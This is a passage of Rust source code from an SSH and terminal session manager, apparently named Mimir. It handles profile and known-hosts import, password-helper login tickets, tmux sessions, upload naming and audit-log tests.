fn copy_production_profiles(profiles: &Profiles, from: Option<&std::path::Path>) -> Response {
    let Some(from) = from else {
        return error(
            ErrorCode::Unavailable,
            "this is the user's own Mimir: there is no other one to copy from",
        );
    };
    let Ok((copies, damaged)) = crate::profiles::copies_from(from) else {
        // The reason names the path; what the user can check is said.
        return error(
            ErrorCode::Unavailable,
            "the profiles of the user's own Mimir could not be read",
        );
    };
    // A copy is taken over whole, or handed to the user to adjust: with
    // what stayed behind of its original it is never counted away.
    take_over_profiles(
        profiles,
        copies.into_iter().map(|(copy, left)| (copy, Some(left))),
        damaged,
        Profiles::save_to_be_confirmed,
    )
}

/// Stores each of these profiles with `save`, unless one like it (the same
/// name for the same user on the same host and port) is here already.
///
/// A candidate that comes with a word about what stayed behind of its
/// original is a copy from another instance: one that is refused is given
/// back with its problems instead of being counted as not usable, and what
/// stayed behind is said for each that was stored
/// (`mimir_proto::copies`).
fn take_over_profiles(
    profiles: &Profiles,
    candidates: impl Iterator<Item = (SshProfile, Option<mimir_proto::CopyLeftBehind>)>,
    mut skipped: usize,
    save: impl Fn(&Profiles, &SshProfile) -> Response,
) -> Response {
    let mut there = match profiles.list() {
        Response::Profiles { profiles, .. } => profiles,
        other => return other,
    };
    let same = |a: &SshProfile, b: &SshProfile| {
        a.name == b.name && a.host == b.host && a.port == b.port && a.user == b.user
    };
    let (mut added, mut known) = (0, 0);
    let (mut to_adjust, mut left_behind) = (Vec::new(), Vec::new());
    for (candidate, left) in candidates {
        if there.iter().any(|profile| same(profile, &candidate)) {
            known += 1;
            continue;
        }
        match (save(profiles, &candidate), left) {
            (Response::ProfileSaved { profile }, left) => {
                added += 1;
                there.push(*profile);
                left_behind.extend(left.filter(mimir_proto::CopyLeftBehind::any));
            }
            // A copy that is not stored as it is goes to the user, with
            // what is wrong with it.
            (Response::ProfileRefused { problems }, Some(_)) => {
                to_adjust.push(mimir_proto::CopyToAdjust {
                    profile: Box::new(candidate),
                    problems,
                });
            }
            // A profile of the earlier Mimir that passed the check of its
            // source and not that of the store is counted with the ones
            // that cannot be used.
            (Response::ProfileRefused { .. }, None) => skipped += 1,
            (other, _) => return other,
        }
    }
    let count = |number: usize| u32::try_from(number).unwrap_or(u32::MAX);
    Response::ProfilesImported {
        added: count(added),
        known: count(known),
        skipped: count(skipped),
        to_adjust,
        left_behind,
    }
}

/// The answer where the last attempt of a pane did not end with a changed
/// host key `ssh` named in its exact form.
fn no_changed_key() -> Response {
    error(
        ErrorCode::Unavailable,
        "the last connection of this pane did not end with a changed host key ssh named",
    )
}

/// Takes over the known hosts of the Go version from its file into Mimir's
/// own file of known hosts (`crate::known_hosts`). The file of the Go
/// version is read, and the user's own files of known hosts that `ssh -G`
/// names for its hosts (compared with, never written; finding M8).
fn import_go_known_hosts(
    old: Option<&std::path::Path>,
    client: Option<&SshClient>,
    home: Option<&std::path::Path>,
    seals: &crate::seal::Seals,
) -> Response {
    let own = client.and_then(|client| client.own_known_hosts.as_deref());
    let Some(old) = old else {
        return error(
            ErrorCode::Unavailable,
            "the core was not told where the earlier Mimir kept its known hosts",
        );
    };
    let Some(own) = own else {
        return error(
            ErrorCode::Unavailable,
            "the core has no file of known hosts of its own",
        );
    };
    // The files `ssh` reads for any host, and for each host of the old
    // file: a `Host` block may name files of its own.
    let users_files = |hosts: &[(String, u16)]| {
        let client = client?;
        if hosts.len() > crate::known_hosts::MAX_ASKED_HOSTS {
            return None;
        }
        let any = ("known-hosts-import.invalid".to_owned(), 22);
        let mut files = Vec::new();
        for (host, port) in std::iter::once(&any).chain(hosts) {
            let dump = client.known_hosts_dump(host, *port)?;
            // A file word that cannot be named as a file: nothing is
            // compared, so nothing is taken over (finding M3).
            files.extend(crate::known_hosts::files_named(&dump, home)?);
        }
        Some(files)
    };
    match host_keys::import(old, own, users_files, seals) {
        Ok(report) => report.response(),
        Err(refused) => {
            let code = match refused {
                crate::known_hosts::ImportError::NoFile
                | crate::known_hosts::ImportError::OwnFile
                | crate::known_hosts::ImportError::UsersFiles => ErrorCode::Unavailable,
                crate::known_hosts::ImportError::TooLarge
                | crate::known_hosts::ImportError::NotText => ErrorCode::Invalid,
            };
            error(code, refused.to_string())
        }
    }
}

/// What the login of a connection needs to get a stored secret of its
/// profile through the password helper (`crate::askpass`).
struct LoginPlan {
    server: Arc<AskpassServer>,
    /// The source of secrets the profile names: the vault, or the system's
    /// keyring.
    source: Arc<dyn SecretSource>,
    /// The same source, if it is not the vault: the password helper reads
    /// the secret there instead (`AskpassServer::issue_from`).
    elsewhere: Option<Arc<dyn SecretSource>>,
    profile: String,
    /// What vouches for the profile when a secret is handed out; without
    /// one nothing is.
    vouch: Option<crate::profiles::Vouch>,
    /// The home of the user: a key path of the profile that starts with
    /// `~/` is below it.
    home: Option<PathBuf>,
}

impl LoginPlan {
    /// A ticket for the login of the connection of this place, if the
    /// source of the profile holds a secret of it (only its names are
    /// looked at; a locked vault and a locked keyring have them too) and
    /// `ssh` may be given one there.
    ///
    /// Beside it, why a secret the source holds is withheld from a hop
    /// whose host key is not really checked, for the pane to say
    /// (`ConnectFailure::SecretWithheld`). That is decided here, once, for
    /// every source: a secret from the keyring is withheld exactly where
    /// one from the vault is.
    async fn ticket(
        &self,
        host: &SshHost,
        place: &crate::ssh::Place,
        pane: PaneId,
    ) -> (Option<Ticket>, Option<mimir_proto::ssh::ConnectFailure>) {
        let source = Arc::clone(&self.source);
        let kept = match tokio::task::spawn_blocking(move || source.kept()).await {
            Ok(Ok(kept)) => kept,
            _ => return (None, None),
        };
        let kept = crate::hop_secrets::kept_of(&kept, &self.profile);
        if kept.is_empty() {
            return (None, None);
        }
        let found = host.login_hops(place, &kept, self.home.as_deref()).await;
        if found.hops.is_empty() {
            return (None, found.withheld);
        }
        let vouching: crate::askpass::Vouching = {
            let vouch = self.vouch.clone();
            Arc::new(move || vouch.as_ref().is_some_and(crate::profiles::Vouch::holds))
        };
        (
            self.server.issue_from(
                &self.profile,
                pane,
                found.hops,
                vouching,
                self.elsewhere.clone(),
            ),
            found.withheld,
        )
    }
}

/// What the steps of a pane on a host need to know.
struct Plan {
    /// The pane the steps are for.
    pane: PaneId,
    /// The way back into the core, to tell it the mark of a session that
    /// was there already.
    back: mpsc::WeakSender<Envelope>,
    /// The mark for the environment of the shell, if it starts without a
    /// session; with the hooks of the host forwarded, for a new session
    /// too.
    mark: Option<PaneMark>,
    /// What the login of the connection needs to get a stored secret of the
    /// profile through the password helper, if the core serves one.
    login: Option<LoginPlan>,
    /// What the login needs if the profile logs in with an SSH key of
    /// Mimir's.
    key: Option<KeyLogin>,
    /// What a login with a chosen key does where the user's settings
    /// would offer other keys too.
    keys: crate::ssh::KeysWay,
    /// The question about the way of a profile whose seal does not count:
    /// where it stands, the pane asks it instead of connecting. A
    /// connection that stands is used without it: it leads where it was
    /// made to.
    unconfirmed: Option<mimir_proto::ssh::ConnectFailure>,
    /// The local file with the user's own shell settings, if the profile
    /// asks for them: the shell of a new session starts with them.
    own_settings: Option<crate::own_shell::Seen>,
    /// Whether the pane is to get a session in tmux on the host. Without
    /// one it gets a shell there, and the other fields about the session
    /// say nothing.
    wants_session: bool,
    /// The name of the pane's session: a new one, or one that is taken up.
    session: String,
    /// The session is not made if the host does not have it.
    must_be_there: bool,
    scrollback: usize,
    /// Where the session is written down for the next run.
    remembered: HostSessions,
    /// The pane only tests the login (`Request::TestSshProfile`): it ends
    /// with the first step, and nothing runs on the host.
    test: bool,
    /// The user had isolated the pane of this session: its shell, if it is
    /// made anew, keeps its history in no file.
    isolated: bool,
}

/// Does something with the remembered sessions away from the runtime: it
/// reads and writes files.
async fn on_disk(work: impl FnOnce() + Send + 'static) {
    let _ = tokio::task::spawn_blocking(work).await;
}

/// The two steps of a pane on a host whose profile asks for a session:
/// `ssh` makes the connection in the pane, where the user sees and answers
/// what it asks; then the pane goes into a session of its own on the
/// host, which outlives the pane and the connection. A host that cannot
/// keep sessions gets a plain shell, and the pane says so.
///
/// The session is remembered from the moment it is made until it is over:
/// its program ended, or its pane was closed. A session that was lost, or
/// left because the core stops, stays remembered: the next run takes it
/// up.
async fn run_stages(
    host: Arc<SshHost>,
    stages: Stages,
    pane: mpsc::Sender<PtyEvent>,
    mut plan: Plan,
) {
    // Until its `ssh` runs, a pane that is closed is on its way no longer:
    // it leaves the queue at once, and no login starts for it (finding S8).
    // From then on the pane closes that `ssh` itself.
    //
    // One pane at a time is on its way to a host.
    let Some(turn) = stages.unless_closed(host.turn()).await else {
        return;
    };
    // The pane's place on one of the shared connections of the host, kept
    // until its session has ended.
    let place = match stages.unless_closed(host.place()).await {
        Some(Ok(place)) => place,
        Some(Err(failure)) => return fail(&pane, &failure).await,
        None => return,
    };
    let login = plan.login.take();
    let key = plan.key.take();
    let Some(stands) = stages.unless_closed(host.stands(&place)).await else {
        return;
    };
    // The question about the file with the user's shell settings is one
    // about what is sent, not about the way: it is asked also where the
    // connection stands.
    let about_shell = matches!(
        &plan.unconfirmed,
        Some(mimir_proto::ssh::ConnectFailure::UnconfirmedWay { way })
            if way.shell_settings.is_some()
    );
    if let Some(asked) = plan.unconfirmed.take_if(|_| about_shell) {
        let failure = HostError::Unreached(asked.clone());
        let _ = pane.send(PtyEvent::Unreached(asked)).await;
        return fail(&pane, &failure).await;
    }
    // A connection that stands is used as it is, without a word.
    if !stands {
        // The way nobody vouches for: the user sees it and says yes, or
        // nothing starts, and nothing of the vault is touched for it.
        if let Some(asked) = plan.unconfirmed.take() {
            let failure = HostError::Unreached(asked.clone());
            let _ = pane.send(PtyEvent::Unreached(asked)).await;
            return fail(&pane, &failure).await;
        }
        // A token for the password helper, if the vault holds a secret of
        // the profile: good for this step alone, and gone with it.
        let (ticket, withheld) = match &login {
            Some(login) => {
                let issued = login.ticket(&host, &place, plan.pane);
                match stages.unless_closed(issued).await {
                    Some(issued) => issued,
                    None => return,
                }
            }
            None => (None, None),
        };
        // A secret the vault holds and Mimir did not give, because the
        // host key is not really checked there: the pane says why and how
        // to change it, and `ssh` asks in the pane as it would anyway.
        // The log of the logins keeps that it happened (finding M6).
        if let Some(withheld) = withheld {
            if let Some(login) = &login {
                login
                    .server
                    .withheld_for_host_key(&login.profile, plan.pane)
                    .await;
            }
            let _ = pane.send(PtyEvent::Unreached(withheld)).await;
        }
        // Dropped before its `ssh` runs, the login leaves nothing: what it
        // made ready (a key out of the vault, a private configuration) goes
        // with it.
        let login = host.connect_with_ticket(
            &place,
            stages.size(),
            ticket.as_ref(),
            key.as_ref(),
            &plan.keys,
        );
        let connecting = match stages.unless_closed(login).await {
            None => return,
            Some(Ok(connecting)) => connecting,
            Some(Err(failure)) => {
                // A login that Mimir did not start says why in Mimir's
                // words, as a connection that was not made: a login with a
                // chosen key that would offer others too, or one with a
                // key of Mimir's that could not be made ready.
                if let HostError::Unreached(said) = &failure {
                    let _ = pane.send(PtyEvent::Unreached(said.clone())).await;
                } else if let Some(problem) = key.as_ref().and_then(KeyLogin::failure) {
                    let failure = mimir_proto::ssh::ConnectFailure::KeyLogin { problem };
                    let _ = pane.send(PtyEvent::Unreached(failure)).await;
                }
                return fail(&pane, &failure).await;
            }
        };
        let (backend, mut events) = connecting.into_parts();
        if !stages.go_on(backend) {
            return;
        }
        // What `ssh` prints while it makes the connection, kept to say
        // why if it is not made. Only this step is read: it runs nothing
        // on the host, and what the session prints later never comes here.
        let mut said = Vec::new();
        match relay_noting(&mut events, &pane, &mut said).await {
            // A test ends here: the login is done, and nothing is to run
            // on the host. The connection stays for its while, as after
            // the last pane.
            Some(Exit::Code(0)) if plan.test => {
                let _ = pane.send(PtyEvent::Exited(Exit::Code(0))).await;
                return;
            }
            Some(Exit::Code(0)) => stages.pause(),
            // No connection: the pane ends the way `ssh` did, with its
            // words in it, and with Mimir's own words for the window.
            Some(exit) => {
                if let Some(failure) = host.connect_failure(&said, exit) {
                    let _ = pane.send(PtyEvent::Unreached(failure)).await;
                }
                let _ = pane.send(PtyEvent::Exited(exit)).await;
                return;
            }
            None => return,
        }
    } else if plan.test {
        // The connection came up after the test was asked for: it stands,
        // which is what the test wanted to know, and nobody logged in.
        let _ = pane.send(PtyEvent::Exited(Exit::Code(0))).await;
        return;
    }
    let Plan {
        pane: pane_id,
        back,
        mark,
        login: _,
        key: _,
        keys: _,
        unconfirmed: _,
        own_settings,
        wants_session,
        session,
        must_be_there,
        scrollback,
        remembered,
        test: _,
        isolated,
    } = plan;
    // The connection stands: if the profile asks for the hooks of the
    // host, their socket is forwarded over it now, once for the
    // connection, and the pane gets its path.
    let hooked = host.hooks_wanted() && host.start_hooks().await == HostHooksForward::Up;
    let kept = wants_session && host.capabilities().await.resume;
    // Whether the pane comes back to a program that ran on, or gets a
    // session that is new: asked before the session is touched.
    let resumed = kept && host.sessions().await.contains(&session);
    if must_be_there && !resumed {
        // Somebody named a session that is not there. Nothing is made in
        // its name.
        let gone = HostError::Invalid(format!("the session {session} is not on the host any more"));
        return fail(&pane, &gone).await;
    }
    if kept {
        // Written down before the session is made: a session nobody
        // remembers would run on a host unseen.
        let (remembered, profile, name) = (
            remembered.clone(),
            host.profile_id().to_owned(),
            session.clone(),
        );
        on_disk(move || remembered.remember(&profile, &name)).await;
    }
    let spec = SessionSpec {
        session: kept.then(|| session.clone()),
        command: None,
        directory: None,
        size: stages.size(),
        scrollback,
        isolated,
    };
    // A session that is there has its shell; only a new one starts with
    // the user's own settings. A file that cannot be read or carried ends
    // the pane with the reason: no shell with other settings than those
    // that were asked for.
    // A shell without a session gets the mark of its pane; a session has
    // none, unless the hooks of the host reach Mimir: then a new session
    // gets it too, and the hooks in it name it.
    let mark = mark.as_ref().filter(|_| !kept || hooked);
    let opened = match own_settings.filter(|_| !resumed) {
        None => host.open_with_mark(&place, spec, mark),
        Some(seen) => match crate::own_shell::read(seen).await {
            Ok(own) => host.open_with_settings(&place, spec, &own, mark).await,
            Err(refused) => Err(HostError::ShellSettings(refused)),
        },
    };
    let opened = match opened {
        Ok(opened) => opened,
        Err(failure) => {
            // For the window in the user's language; the pane has the detail.
            if let HostError::ShellSettings(refused) = &failure {
                let said = mimir_proto::ssh::ConnectFailure::ShellSettings {
                    problem: refused.problem,
                };
                let _ = pane.send(PtyEvent::Unreached(said)).await;
            }
            return fail(&pane, &failure).await;
        }
    };
    let (backend, mut events) = opened.into_parts();
    // A session that is taken up brings its own picture: tmux clears the
    // terminal and writes what the session shows.
    if kept
        && !resumed
        && pane
            .send(PtyEvent::Output(SESSION_STARTS.to_vec()))
            .await
            .is_err()
    {
        // The pane is gone: the session that was just made goes with it.
        backend.close(Closing::End);
        let name = session.clone();
        on_disk(move || remembered.forget(&name)).await;
        return;
    }
    // A session that was there keeps the mark it was made with, and the
    // hooks in it name that one: the pane takes it over.
    if kept && resumed && hooked {
        if let (Some(found), Some(back)) = (host.session_mark(&session).await, back.upgrade()) {
            let told = Envelope::SessionMark {
                pane: pane_id,
                mark: found,
            };
            let _ = back.send(told).await;
        }
    }
    let said = kept.then(|| Kept {
        session: session.clone(),
        resumed,
    });
    let heard = stages.go_on(backend) && pane.send(PtyEvent::Kept(said)).await.is_ok();
    let exit = if heard {
        relay_after(&mut events, &pane, Some(turn)).await
    } else {
        // The pane was closed in the meantime; the step was closed the
        // way the pane was.
        Some(Exit::Unknown)
    };
    // The session is over when tmux says so and the pane was not just
    // left running because the core stops. A session that was lost runs
    // on, and so does one that was left.
    if kept && exit == Some(Exit::Unknown) && !stages.was_left() {
        let name = session.clone();
        on_disk(move || remembered.forget(&name)).await;
    }
    // A shell without a session rides on the shared connection and never
    // logs in by itself (`docs/SPEC.md`, "Nur die Anmeldung meldet sich
    // an"). Where `ssh` failed (255) and the connection is gone, the pane
    // says so in Mimir's words; opening it again is the login.
    if heard && !kept && matches!(exit, Some(Exit::Code(255))) && !host.stands(&place).await {
        let line = format!("\r\n{}\r\n", crate::ssh::MASTER_GONE).into_bytes();
        let _ = pane.send(PtyEvent::Output(line)).await;
    }
    if let (true, Some(exit)) = (heard, exit) {
        let _ = pane.send(PtyEvent::Exited(exit)).await;
    }
}

/// The kinds of picture that are put on a host.
const IMAGE_KINDS: [&str; 6] = ["png", "jpg", "jpeg", "gif", "webp", "bmp"];

/// The name an upload gets on the host: `paste-` or `drop-`, the time, a
/// random part, and for a file its own name with everything but letters,
/// digits, dots, dashes and underscores replaced.
fn upload_name(source: &UploadSource) -> Result<String, Response> {
    let random = crate::store::Store::new_id()
        .map_err(|failure| error(ErrorCode::Unavailable, failure.to_string()))?;
    let random = &random[..8];
    let time = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map_or(0, |since| since.as_secs());
    match source {
        UploadSource::Image { bytes, extension } => {
            if !IMAGE_KINDS.contains(&extension.as_str()) {
                return Err(error(ErrorCode::Invalid, "this is no kind of picture"));
            }
            if bytes.len() as u64 > MAX_UPLOAD {
                return Err(error(ErrorCode::Invalid, "the picture is too large"));
            }
            Ok(format!("paste-{time}-{random}.{extension}"))
        }
        UploadSource::File { path } => {
            let own = std::path::Path::new(path)
                .file_name()
                .map(|name| name.to_string_lossy().into_owned())
                .unwrap_or_default();
            let harmless: String = own
                .chars()
                .map(|character| {
                    let plain = character.is_ascii_alphanumeric() || "._-".contains(character);
                    if plain {
                        character
                    } else {
                        '_'
                    }
                })
                .collect();
            // The end of the name says what kind of file it is: that part
            // is kept when the name is long.
            let from = harmless.len().saturating_sub(64);
            let kept = harmless[from..].trim_start_matches('.');
            let kept = if kept.is_empty() { "file" } else { kept };
            Ok(format!("drop-{time}-{random}-{kept}"))
        }
    }
}

/// The path a host named for the upload `to` (below the home there), if it
/// can be typed into a pane: absolute, of a sane length, ending with
/// exactly what Mimir asked for, and without a character that does not show
/// or does something (`mimir_proto::hidden`).
fn uploaded_path(told: &str, to: &str) -> Option<String> {
    let path = crate::host::directory_text(told.as_bytes())?;
    let home = path.strip_suffix(to)?;
    (home.ends_with('/') && !path.chars().any(mimir_proto::hidden::is_hidden)).then_some(path)
}

/// Reads a file that is to be put on a host: a regular file of at most
/// `MAX_UPLOAD` bytes.
async fn read_upload(path: &str) -> Result<Vec<u8>, Response> {
    let unreadable = |_| error(ErrorCode::Invalid, "the file cannot be read");
    let found = tokio::fs::metadata(path).await.map_err(unreadable)?;
    if !found.is_file() {
        return Err(error(ErrorCode::Invalid, "this is no file"));
    }
    if found.len() > MAX_UPLOAD {
        return Err(error(ErrorCode::Invalid, "the file is too large"));
    }
    tokio::fs::read(path).await.map_err(unreadable)
}

/// Where the shell of each of these panes on this machine works: the
/// working directory of the first process of its session, as the system
/// tells it, held to a directory Mimir takes ([`crate::host::directory_text`]).
/// A pane whose session or directory cannot be told right now is left out;
/// the whole round takes at most [`BRANCH_PATIENCE`].
async fn session_directories(
    host: &dyn Host,
    asked: Vec<(PaneId, String)>,
) -> Vec<mimir_proto::SessionDirectory> {
    let mut found = Vec::new();
    let round = async {
        for (pane, session) in asked {
            let Ok(Some(first)) = host.first_process(&session).await else {
                continue;
            };
            let Ok(Some(directory)) = host.working_directory(first).await else {
                continue;
            };
            let Some(directory) = crate::host::directory_text(directory.as_bytes()) else {
                continue;
            };
            found.push(mimir_proto::SessionDirectory {
                pane,
                session,
                directory,
            });
        }
    };
    let _ = tokio::time::timeout(BRANCH_PATIENCE, round).await;
    found
}

/// How long is waited before each further question for a session that its
/// host does not list yet: a pane is there a moment before its session.
const SESSION_MADE_WAITS: [std::time::Duration; 4] = [
    std::time::Duration::from_millis(250),
    std::time::Duration::from_millis(750),
    std::time::Duration::from_secs(2),
    std::time::Duration::from_secs(4),
];

/// When tmux made this session on the host, by the clock of the host.
/// `None` if the host does not say it, or does not list the session after
/// a few seconds.
async fn session_made(host: &dyn Host, session: &str) -> Option<u64> {
    let mut waits = SESSION_MADE_WAITS.into_iter();
    loop {
        let details = tokio::time::timeout(BRANCH_PATIENCE, host.session_details())
            .await
            .ok()?
            .ok()?;
        if let Some(detail) = details
            .sessions
            .into_iter()
            .find(|detail| detail.name == session)
        {
            return detail.created;
        }
        tokio::time::sleep(waits.next()?).await;
    }
}

/// Answers a request with work that reads or writes files, off the core's
/// own task: the core never waits for a disk.
fn answer_later(
    reply: oneshot::Sender<Response>,
    work: impl FnOnce() -> Response + Send + 'static,
) {
    tokio::spawn(async move {
        let response = tokio::task::spawn_blocking(work).await.unwrap_or_else(|_| {
            error(
                ErrorCode::Unavailable,
                "the work on the stored data did not finish",
            )
        });
        let _ = reply.send(response);
    });
}

fn unknown(pane: PaneId) -> Response {
    error(ErrorCode::UnknownPane, format!("there is no pane {pane}"))
}

fn check_size(columns: u16, rows: u16) -> Result<(), Response> {
    let fits = (1..=MAX_COLUMNS).contains(&usize::from(columns))
        && (1..=MAX_SCREEN_LINES).contains(&usize::from(rows));
    if fits {
        Ok(())
    } else {
        Err(error(
            ErrorCode::Invalid,
            format!(
                "a pane has 1 to {MAX_COLUMNS} columns and 1 to {MAX_SCREEN_LINES} rows, \
                 not {columns} by {rows}"
            ),
        ))
    }
}

mod agent_state;
mod answer_watched;
mod boxed_panes;
mod by_key;
mod checked_calls;
mod checking_entries;
use agent_state::Before;
pub(crate) use checked_calls::{About, Speaker};
pub(crate) use checking_entries::count_for;
mod closed;
mod entered;
mod hands;
pub(crate) mod held_calls;
mod hooks_here;
mod pane_root;
mod past_sessions;
mod peer_inside;
mod question_doubt;
pub(crate) mod terminal_key;
pub(crate) use question_doubt::UNTOLD;
mod runtimes;
mod shell_place;
mod start;
mod talk_to;
mod typed_into;

#[cfg(test)]
mod failed_tests;

#[cfg(test)]
mod stalled_tests;

#[cfg(test)]
mod proof_tests;

#[cfg(test)]
mod by_key_tests;

#[cfg(test)]
mod vault_gone_tests;

#[cfg(test)]
#[path = "core_copies_tests.rs"]
mod copies_tests;

#[cfg(test)]
mod tests {
    use super::*;

    /// Review of `0ff8ebee`, M3. Fails if a lost register beside the vault is
    /// written nowhere, or again and again.
    #[test]
    fn a_lost_register_beside_the_vault_is_written_into_the_log_once() {
        let place = tempfile::tempdir().unwrap();
        let hooks = place.path().join("hooks");
        let log = AuditLog::open(&hooks).unwrap();
        let store = Arc::new(crate::store::Store::open(&place.path().join("data")).unwrap());
        let planted = serde_json::json!({"v": 1});
        let id = "11a1750be51de07e11a1750be51de07e";
        store.put(crate::seal::BESIDE_KIND, id, &planted).unwrap();
        let seals = crate::seal::Seals::new(crate::seal::MemorySeals::locked());
        seals.limits_place(&store);
        let held = std::fs::File::open(&hooks).unwrap();
        held.lock().unwrap();
        limits_lost(&seals, Some(&log));
        drop(held);
        limits_lost(&seals, Some(&log));
        limits_lost(&seals, Some(&log));
        let words = log.recent(10).unwrap().entries;
        let words: Vec<&str> = words.iter().map(|entry| entry.tool.as_str()).collect();
        assert_eq!(words, [crate::seal::LIMITS_LOST]);
    }

    /// Finding L1 of the review of `0ff8ebee..cbf46a5f`. Another window lowers
    /// a level while the proof for the end of the vault is checked. Fails if
    /// the vault is deleted all the same: the level would come back higher.
    #[test]
    fn a_vault_stays_when_another_window_restricted_something_during_the_proof() {
        use crate::limits::register::{Kept, Register};
        use crate::limits::Limits;
        use crate::seal::{Seals, VaultSeals};
        use crate::secrets::Secret;

        const MASTER: &[u8] = b"correct horse battery";
        let place = tempfile::tempdir().unwrap();
        let at = place.path().join("vault");
        let store = Arc::new(crate::store::Store::open(&place.path().join("data")).unwrap());
        let ours = Arc::new(Vault::open(&at));
        ours.set_up(&Secret::new(MASTER.to_vec())).unwrap();
        let theirs = Arc::new(Vault::open(&at));
        theirs.unlock(&Secret::new(MASTER.to_vec())).unwrap();
        let other = Register::new(Arc::new(VaultSeals::new(theirs)));
        other.make(&Limits::default(), false).unwrap();
        let seals = Seals::of_vault(ours.clone());
        let memory = MemoryGuard::new(Hardened::WHOLE, None);
        let delete = || {
            let proof = VaultProof::Master {
                master: mimir_proto::SecretText::new(String::from_utf8(MASTER.to_vec()).unwrap()),
            };
            delete_vault(&memory, Some(&ours), None, &seals, &proof, &ours.name())
        };
        assert!(seals.note_end(&store));
        let shown = crate::limits::Shown {
            place: crate::limits::Place {
                profile: None,
                session: "work".to_owned(),
            },
            made: None,
            ours: false,
            by_profile: std::collections::BTreeSet::new(),
        };
        let lowered = crate::limits::Take::AtMost(shown, mimir_proto::control::Level::Read);
        other.take(&lowered).unwrap();
        assert!(matches!(delete(), Err(Response::Error { .. })));
        assert_ne!(ours.state(), VaultState::NotSetUp);
        assert!(
            matches!(other.read(true), Kept::Is(_)),
            "nothing of it went"
        );
        // Asked again, it goes.
        seals.end_not_done();
        assert!(seals.note_end(&store));
        assert!(delete().is_ok());
        assert_eq!(ours.state(), VaultState::NotSetUp);
    }

    /// Block R5c. Fails if a register that is damaged while the vault is open
    /// is said nowhere before the next opening, or again and again.
    #[test]
    fn a_register_damaged_in_an_open_vault_is_written_into_the_log_once() {
        let place = tempfile::tempdir().unwrap();
        let log = AuditLog::open(&place.path().join("hooks")).unwrap();
        let vault = crate::seal::MemorySeals::open();
        let seals = crate::seal::Seals::new(vault.clone());
        let _ = seals.reading();
        let index = vault.get_raw(crate::seal::INDEX_NAME).unwrap();
        let said = || {
            seals_each_minute(&seals, Some(&log));
            log.recent(10).unwrap().entries.len()
        };
        assert_eq!(said(), 0);
        for times in 1..3 {
            vault.put_raw(crate::seal::INDEX_NAME, b"nonsense");
            assert_eq!(said(), times);
            vault.lock();
            assert_eq!(said(), times);
            vault.unlock();
            assert_eq!(said(), times, "the same one");
            vault.put_raw(crate::seal::INDEX_NAME, &index);
            assert_eq!(said(), times);
        }
    }

    /// Review of `aff75f1c`, L5. Fails if a finding the log did not take is
    /// dropped: the word about a swapped key never came.
    #[test]
    fn a_finding_about_the_key_of_the_record_waits_for_a_log_that_takes_it() {
        let place = tempfile::tempdir().unwrap();
        let hooks = place.path().join("hooks");
        let log = AuditLog::open(&hooks).unwrap();
        let store = RecordStore::open(&place.path().join("record")).unwrap();
        let vault = Vault::open(&place.path().join("vault"));
        let opened = || record_after_opening(Some(&store), Some(&vault), Some(&log));
        store.give_back_finding(record::KeyCheck::Swapped);
        let held = std::fs::File::open(&hooks).unwrap();
        held.lock().unwrap();
        opened();
        drop(held);
        assert!(log.recent(10).unwrap().entries.is_empty());
        opened();
        opened();
        let words = log.recent(10).unwrap().entries;
        assert_eq!(words.len(), 1);
        assert_eq!(words[0].tool, record::KEY_SWAPPED_WORD);
    }

    /// Finding H3 of the third review: seals whose key or index is gone
    /// from the vault are never silent. After an opening that finds them
    /// so, the log says it; after one that reads them, nothing is written.
    #[test]
    fn seals_that_do_not_read_after_an_opening_are_written_into_the_log() {
        let place = tempfile::tempdir().unwrap();
        let log = AuditLog::open(&place.path().join("hooks")).unwrap();
        let broken = crate::seal::MemorySeals::open();
        broken.put_raw(crate::seal::KEY_NAME, b"short");
        seals_after_opening(&crate::seal::Seals::new(broken.clone()), Some(&log));
        assert_eq!(
            broken.get_raw(crate::seal::KEY_NAME),
            Some(b"short".to_vec())
        );
        let fine = crate::seal::MemorySeals::open();
        seals_after_opening(&crate::seal::Seals::new(fine.clone()), Some(&log));
        assert_eq!(fine.writes(), 0, "looking makes nothing");

        let read = log.recent(10).unwrap();
        assert_eq!(read.damaged, 0);
        let tools: Vec<&str> = read
            .entries
            .iter()
            .map(|entry| entry.tool.as_str())
            .collect();
        assert_eq!(tools, [SEALS_UNREADABLE]);
        assert!(crate::audit::VAULT_ACTIONS.contains(&SEALS_UNREADABLE));
    }

    #[tokio::test]
    async fn a_step_that_cannot_start_says_why_and_ends_as_lost() {
        let (pane, mut heard) = mpsc::channel(4);

        fail(&pane, &HostError::Spawn("ssh was not found".to_owned())).await;

        // The reason is written into the pane, and the pane does not claim
        // that a program has ended: none was reached.
        match heard.recv().await {
            Some(PtyEvent::Output(line)) => {
                let line = String::from_utf8_lossy(&line).into_owned();
                assert!(line.contains("ssh was not found"), "{line}");
                assert!(line.ends_with("\r\n"), "{line:?}");
            }
            other => panic!("no reason: {other:?}"),
        }
        assert!(matches!(
            heard.recv().await,
            Some(PtyEvent::Exited(Exit::Lost))
        ));
    }

    use std::sync::atomic::{AtomicBool, Ordering};
    use std::time::Duration;

    use crate::host::{Answer, Capabilities, FileInfo, HomePath};
    use mimir_agents::claude::{HookEvent, HookEventName};
    use mimir_proto::{AgentKind, AgentState, VaultAutoLock, WaitsFor};

    /// A machine on which the session `s` has a shell (40) as its first
    /// process, and the shell started Claude Code (41) in `/srv/work`.
    /// Each switch changes how it answers from then on.
    #[derive(Default)]
    struct Machine {
        /// Listing its processes takes until this is off again.
        slow: AtomicBool,
        /// The connection to it is gone: it says so to every question.
        unconnected: AtomicBool,
        /// Claude Code has ended; the shell runs on.
        claude_gone: AtomicBool,
        /// The session has ended.
        session_gone: AtomicBool,
        /// It says when it was asked for its processes, and answers with
        /// what it saw then once it is told to.
        late: AtomicBool,
        asked: tokio::sync::Notify,
        answer: tokio::sync::Notify,
        /// What keeps the panes it opened open.
        kept: Mutex<Vec<(Stages, mpsc::Sender<PtyEvent>)>>,
    }

    impl Host for Machine {
        fn name(&self) -> String {
            "machine".to_owned()
        }

        fn capabilities(&self) -> Answer<'_, Capabilities> {
            Box::pin(async { Capabilities::default() })
        }

        fn open(&self, spec: SessionSpec) -> Result<Session, HostError> {
            let (staged, stages) = Staged::new(spec.size);
            let (to_pane, events) = mpsc::channel(4);
            self.kept
                .lock()
                .unwrap_or_else(std::sync::PoisonError::into_inner)
                .push((stages, to_pane));
            Ok(Session::new(Backend::Staged(staged), events))
        }

        fn sessions(&self) -> Answer<'_, Vec<String>> {
            Box::pin(async { Vec::new() })
        }

        fn end_session<'a>(&'a self, _name: &'a str) -> Answer<'a, Result<(), HostError>> {
            Box::pin(async { Ok(()) })
        }
